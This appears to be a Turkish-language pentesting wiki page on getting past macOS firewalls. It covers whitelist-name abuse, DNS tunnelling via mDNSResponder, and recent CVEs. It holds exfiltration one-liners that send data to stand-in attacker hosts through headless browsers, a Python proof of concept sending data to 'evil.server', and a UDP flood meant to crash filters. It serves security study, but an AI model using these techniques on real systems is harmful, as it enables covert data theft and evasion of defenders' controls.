# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>macOS Güvenlik Duvarlarını Atlatma

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Bulunan teknikler

Aşağıdaki tekniklerin bazı macOS güvenlik duvarı uygulamalarında işe yaradığı görüldü.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>İzin listesi adlarını kötüye kullanma

- Örneğin kötü amaçlı yazılıma **`launchd`** gibi bilinen macOS işlemlerinin adlarını vermek

### <span class="translation-source-anchor" id="synthetic-click"></span>Sentetik Tıklama

- Güvenlik duvarı kullanıcıdan izin isterse, kötü amaçlı yazılıma **izin ver'e tıklatın**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Apple tarafından imzalanmış ikili dosyaları kullanın**

- **`curl`** gibi, ancak **`whois`** gibi başkaları da

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Bilinen Apple etki alanları

Güvenlik duvarı, **`apple.com`** veya **`icloud.com`** gibi bilinen Apple etki alanlarına bağlantılara izin veriyor olabilir. iCloud, C2 olarak kullanılabilir.

### <span class="translation-source-anchor" id="generic-bypass"></span>Genel Atlatma

Güvenlik duvarlarını atlatmak için denenebilecek bazı fikirler

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>İzin verilen trafiği kontrol edin

İzin verilen trafiği bilmek, potansiyel olarak izin listesine alınmış etki alanlarını veya bunlara hangi uygulamaların erişebildiğini belirlemenize yardımcı olur

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>DNS'yi kötüye kullanma

macOS'ta bir işlem DNS sunucusuyla **doğrudan iletişim kurmaz** . Ad çözümleme, Apple tarafından imzalanmış bir sistem arka plan programı olan **XPC** üzerinden **`mDNSResponder`** (`/usr/sbin/mDNSResponder`) tarafından aracılık edilerek gerçekleştirilir; bu nedenle makinedeki her arama, bunu isteyen işlemden değil **`mDNSResponder`'dan** gelen trafik olarak ana makineden çıkar. Bu nedenle güvenlik duvarları bu arka plan programına koşulsuz olarak güvenme eğilimindedir; onu engellemek tüm sistemin ad çözümlemesini bozar.<sup>[[1]](#references)</sup>

Bu da güvenlik duvarı kötü amaçlı yazılımın kendi yuvalarını engellese bile DNS'yi açık kalan bir kanal hâline getirir:<sup>[[1]](#references)</sup>

1. Kötü amaçlı yazılım `evil.com`'a bağlanmaya çalışır. **Kendi** giden bağlantısı güvenlik duvarı tarafından incelenir ve **engellenir**.
2. Bunun yerine kötü amaçlı yazılım, XPC üzerinden `mDNSResponder`'dan `evil.com` adresini **çözümlemesini** ister.
3. Güvenlik duvarı ortaya çıkan sorguyu inceler, kaynak olarak güvenilir ve Apple tarafından imzalanmış çözümleyiciyi görür ve **izin verir**.
4. Sorgu DNS sunucusuna ulaşır ve saldırgan `evil.com` için yetkili sunucuyu çalıştırıyorsa, iletişimin her iki ucunu da kontrol eder.

Saldırgan bu bölgeye sahip olduğundan hiçbir zaman bir “bağlantı” gerekmez: veriler **sorgulanan etiketlerin** (ör. `<encoded-chunk>.evil.com`) içine gizlenerek dışarı sızdırılır; komutlar ise **yanıt kayıtlarının** (TXT, A, CNAME…) içine yerleştirilerek geri gelir. Bu, tamamen izin listesine alınmış bir süreç üzerinden gerçekleştirilen klasik DNS tünellemesidir.

Ayrıcalıksız herhangi bir süreç arka plan hizmetini doğrudan çalıştırabilir; bu da erişim yolunun açık olduğunu doğrulamanın kolay bir yoludur:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Tarayıcı uygulamaları üzerinden

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Süreç enjeksiyonları üzerinden

Herhangi bir sunucuya bağlanmasına izin verilen bir sürece **kod enjekte edebilirseniz** , güvenlik duvarı korumalarını aşabilirsiniz:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>macOS'te yakın dönemde görülen güvenlik duvarı atlatma açıkları (2023-2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Web içerik filtresini (Ekran Süresi) atlatma – **CVE-2024-44206**
Apple, Temmuz 2024'te Ekran Süresi ebeveyn denetimlerinin kullandığı sistem genelindeki “Web içerik filtresini” devre dışı bırakan Safari/WebKit'teki kritik bir hatayı yamaladı.
Özel olarak hazırlanmış bir URI (örneğin, çift URL kodlamalı “://” içeren) Ekran Süresi ACL'si tarafından tanınmaz, ancak WebKit tarafından kabul edilir; bu nedenle istek filtrelenmeden dışarı gönderilir. Böylece bir URL açabilen herhangi bir süreç (sandbox'lanmış veya imzasız kod dâhil), kullanıcı ya da bir MDM profili tarafından açıkça engellenmiş alan adlarına erişebilir.<sup>[[2]](#references)</sup>

Uygulamalı test (yama uygulanmamış sistem):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>macOS 14 “Sonoma”nın ilk sürümlerindeki Paket Filtresi (PF) kural sıralama hatası
Apple, macOS 14'ün beta sürecinde **`pfctl`** etrafındaki kullanıcı alanı sarmalayıcısında bir gerilemeye yol açtı.
 `quick` anahtar sözcüğüyle eklenen kurallar (birçok VPN acil kapatma özelliğinin kullandığı) sessizce yok sayıldı ve VPN/güvenlik duvarı arayüzü trafiğin *engellendiğini* bildirse bile trafik sızıntılarına neden oldu. Hata birkaç VPN sağlayıcısı tarafından doğrulandı ve RC 2'de (derleme 23A344) düzeltildi.<sup>[[6]](#references)</sup>

Hızlı sızıntı denetimi:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Apple imzalı yardımcı servislerin kötüye kullanılması (eski – macOS 11.2 öncesi)
macOS 11.2 öncesinde **`ContentFilterExclusionList`** , **`nsurlsessiond`** ve App Store gibi yaklaşık 50 Apple ikili dosyasının Network Extension çerçevesiyle uygulanan tüm soket filtreli güvenlik duvarlarını (LuLu, Little Snitch vb.) atlamasına izin veriyordu.
Kötü amaçlı yazılımlar, hariç tutulan bir süreci başlatabilir veya bu sürece kod enjekte edebilir ve kendi trafiğini zaten izin verilen soket üzerinden tünelleyebilirdi. Apple, macOS 11.2'de hariç tutma listesini tamamen kaldırdı; ancak bu teknik, yükseltilemeyen sistemlerde hâlâ geçerlidir.<sup>[[3]](#references)</sup>

Kavram kanıtlama örneği (11.2 öncesi):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>Ağ Uzantısı etki alanı filtrelerini atlatmak için QUIC/ECH (macOS 12+)
NEFilter Paket/Veri Sağlayıcıları, TLS ClientHello SNI/ALPN bilgilerine göre çalışır. **QUIC üzerinden HTTP/3 (UDP/443)** ve **Şifrelenmiş İstemci Merhaba (ECH)** kullanıldığında SNI şifreli kalır, NetExt akışı ayrıştıramaz ve ana makine adı kuralları çoğu zaman açık izin durumunda başarısız olur; böylece kötü amaçlı yazılımlar DNS'e dokunmadan engellenmiş etki alanlarına erişebilir.<sup>[[5]](#references)</sup>

En küçük PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

QUIC/ECH hâlâ etkinse bu, ana makine adı filtrelerini atlatmanın kolay bir yoludur.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>macOS 15 “Sequoia” Ağ Uzantısı kararsızlığı (2024–2025)
15.0/15.1'in ilk sürümleri, üçüncü taraf **Ağ Uzantısı** filtrelerinin (LuLu, Little Snitch, Defender, SentinelOne vb.) çökmesine neden oluyor. Filtre yeniden başladığında macOS akış kurallarını kaldırıyor ve birçok ürün açık izin durumunda başarısız oluyor. Filtreyi binlerce kısa UDP akışıyla doldurmak (veya QUIC/ECH'yi zorlamak) çökmeyi tekrar tekrar tetikleyebilir ve GUI hâlâ güvenlik duvarının çalıştığını gösterirken C2/veri sızdırma için bir fırsat penceresi bırakabilir.<sup>[[4]](#references)</sup>

Hızlı yeniden oluşturma (güvenli laboratuvar makinesi):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Modern macOS için araç ipuçları

1. GUI güvenlik duvarlarının oluşturduğu mevcut PF kurallarını inceleyin:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. *giden ağ* yetkisine zaten sahip olan ikili dosyaları listeleyin (başkasının yetkilerinden yararlanmak için kullanışlıdır):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Objective-C/Swift ile kendi Ağ Uzantısı içerik filtrenizi programlı olarak kaydedin.  
   Paketleri yerel bir sokete yönlendiren köksüz, en küçük bir PoC Patrick Wardle'ın **LuLu** kaynak kodunda bulunabilir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [DEF CON 26 - Patrick Wardle - Ateş ve Buz: macOS Güvenlik Duvarlarını Yapmak ve Bozmak](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Apple web içerik filtresini atlatma, engellenen içeriğe sınırsız erişim sağlıyor (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple, Uygulamaların Güvenlik Duvarı Güvenliğini Atlatmasına İzin Veren macOS Özelliğini Kaldırdı - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [macOS Sequoia Güncellemesinden Sonra Siber Güvenlik Ürünleri Çalışmaz Hale Geliyor - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Kötü sitelere macOS bağlantılarını önlemeye yardımcı olmak için ağ korumasını kullanın - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [macOS 14 Sonoma güvenlik duvarı hatası düzeltildi! - Mullvad VPN Blog](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
